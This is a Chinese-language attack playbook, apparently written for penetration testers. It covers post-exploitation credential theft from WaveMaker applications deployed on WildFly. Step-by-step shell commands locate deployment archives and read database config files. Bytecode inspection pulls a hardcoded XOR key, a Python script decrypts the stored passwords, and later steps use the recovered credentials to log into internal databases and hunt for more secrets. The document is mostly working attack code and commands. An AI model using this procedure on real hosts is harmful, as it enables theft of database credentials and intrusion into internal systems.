# WildFly 部署归档 → WaveMaker 数据库口令离线还原

## 0. 适用面
- 中间件：JBoss/WildFly，standalone 部署。
- 应用框架：WaveMaker（WEB-INF/classes/hiberDB.properties + wavemaker-common-*.jar）。
- 前提：已获得该主机的**低权限命令执行或任意文件读**（无需 DB 网络可达、无需应用后台账号）。

## 1. 定位部署归档
WildFly 把每次部署解包进内容仓库：

```
/opt/wildfly/standalone/data/content/<2位hex>/<sha1>/content      # content 本身就是一个 zip/WAR/JAR 包
```

命令：

```bash
# 定位 wildfly home（路径不确定时）
ps -ef | grep -i wildfly | head
find / -maxdepth 4 -type d -name standalone 2>/dev/null

# 列出所有部署包（每个 content 都是可 unzip 的归档）
ls -d /opt/wildfly/standalone/data/content/*/*/content
# 归档名与原始 war 的对应关系常藏在 .deployment 目录
ls /opt/wildfly/standalone/data/content/*/*/   | head
```

先 `unzip -l <content> | head -50` 认一下是哪个应用，再挑业务应用（数量常为十几到几十个，同类副本往往同值，读一个即可）。

## 2. 读数据库配置（关键是 -p 直接吐到 stdout，不落盘）

```bash
mkdir -p /tmp/probe && cd /tmp/probe

# 一次列出所有属性文件
for c in /opt/wildfly/standalone/data/content/*/*/content; do
  unzip -l "$c" 2>/dev/null | grep -iE '\.properties|\.ya?ml' | sed "s|^|$c : |"
done

# 直读（示例：WaveMaker 约定名）
unzip -p /opt/wildfly/standalone/data/content/<xx>/<sha1>/content WEB-INF/classes/hiberDB.properties
```

典型输出形态：

```
hiberDB.driverClassName=org.postgresql.Driver
hiberDB.connectionUrl=jdbc:postgresql://<DB_HOST>:5432/<DB_NAME>
hiberDB.username=<DB_USER>
hiberDB.password=<HEX_CIPHERTEXT>
```

到手即得：内网 DB 地址、库名、库账号、**混淆口令**。口令不是明文，但也不加密（等价于编码），见第 3、4 步。

> 若只有文件读、没有 shell：用任意文件读取漏洞直接读上面这个绝对路径即可（content 是普通文件，路径固定可枚举 sha1 目录）。

## 3. 从产品自带 jar 取密钥与算法（不要猜）

WaveMaker 的 `com.wavemaker.common.util.SystemUtils` 在 static 初始化块里写死了密钥与 XOR 解密：

```bash
cd /tmp/probe
C=/opt/wildfly/standalone/data/content/<xx>/<sha1>/content
unzip -p "$C" WEB-INF/lib/wavemaker-common-6.7.0.RELEASE.jar > /tmp/w.jar
unzip -o /tmp/w.jar 'com/wavemaker/common/util/SystemUtils.class' -d /tmp/probe
javap -p -c com/wavemaker/common/util/SystemUtils > SystemUtils.txt
grep -n -A40 'static {}' SystemUtils.txt
```

从字节码里读出的常量（6.7.0.RELEASE 实测）：

```
KEY = [12, 7, 28, 127, 97, 69, 77, 122, 11]        # 9 字节
decrypt(hex) = hex2bytes -> bytes[i] XOR KEY[i % 9] -> string
字符串带标记：前缀 "wm_-" ，后缀 "==wm-_" ，解密后需剥离
```

## 4. 离线还原明文

```python
#!/usr/bin/env python3
# wm_decrypt.py  <hex> [更多hex...]
import sys

KEY = [12, 7, 28, 127, 97, 69, 77, 122, 11]   # 用第3步从目标 jar 现取

def decrypt(hexstr):
    b = bytes.fromhex(hexstr.strip())
    s = bytes(x ^ KEY[i % len(KEY)] for i, x in enumerate(b))
    return s.decode('utf-8', 'replace')

def strip_marks(s):
    if s.startswith('wm_-') and s.endswith('==wm-_'):
        return s[4:-6]
    return s

for h in sys.argv[1:]:
    d = decrypt(h)
    print(f"{h}\n  raw={d!r}\n  password={strip_marks(d)!r}")
```

自验（往返样例，非真实凭据）：

```
明文  DemoP@ss123
包壳  wm_-DemoP@ss123==wm-_
hex   7b6a4352252020155b4c746f4e537670477c612a43
python3 wm_decrypt.py 7b6a4352252020155b4c746f4e537670477c612a43
  -> wm_-DemoP@ss123==wm-_
```

## 5. 判据

- 解密结果的字节**全部可打印**，且能剥离出 `wm_-...==wm-_` 标记 → 命中。
- 出现大量非打印字符 / 乱码 → KEY 不是这份版本（回第 3 步从目标自带 jar 重取），或该字段不是 SystemUtils 加密的。
- 多个归档解出同一个口令是正常的（同一套构建配置复制部署）。

## 6. 后续利用与边界

- 拿到的是**数据库账号明文**：可直接尝试 JDBC 连接（注意先确认网络可达，很多环境 DB 在内网另一网段，从应用主机上连比从攻击机连更容易成功）。
- 也可在应用主机上用 `psql -h <DB_HOST> -U <DB_USER> -d <DB_NAME>`。
- 注意：本条只证明"配置可读 + 口令可离线还原"，**明文口令用于登录数据库属于另一次动作**，落报告时要分开写，别把未做的连接说成已做的。
- 若库里还有 `hiberDB.username` 之外的账号（如 `log4j`、`mail`），`grep -rhiE 'pass(word)?=' WEB-INF/classes/*.properties` 一次扫全。

## 7. 常见失败原因

1. `/opt/wildfly` 不存在 → 用 `ps -ef | grep -i jboss\|wildfly` 或 `find / -name 'standalone.xml' -maxdepth 6` 定 home。
2. 归档权限不足（`Permission denied`）→ 当前用户不是运行用户；看 `ls -l`，找 0644 的其它 content 或换用户。
3. `unzip: cannot find zipfile directory` → 该 content 是未写完/损坏的包，换下一个。
4. 属性文件名不同 → `unzip -l | grep -iE '\.(properties|yml|yaml|xml)$'` 全列，重点看 `WEB-INF/classes/`。
5. 解密乱码 → 版本 KEY 不同，务必 `javap` 现取；不要复用本条的 KEY。
6. 想直接 `strings` 找明文 → 无效，字段是 XOR 过的；但 `strings` 可以用来找 jar 名/类名定位版本。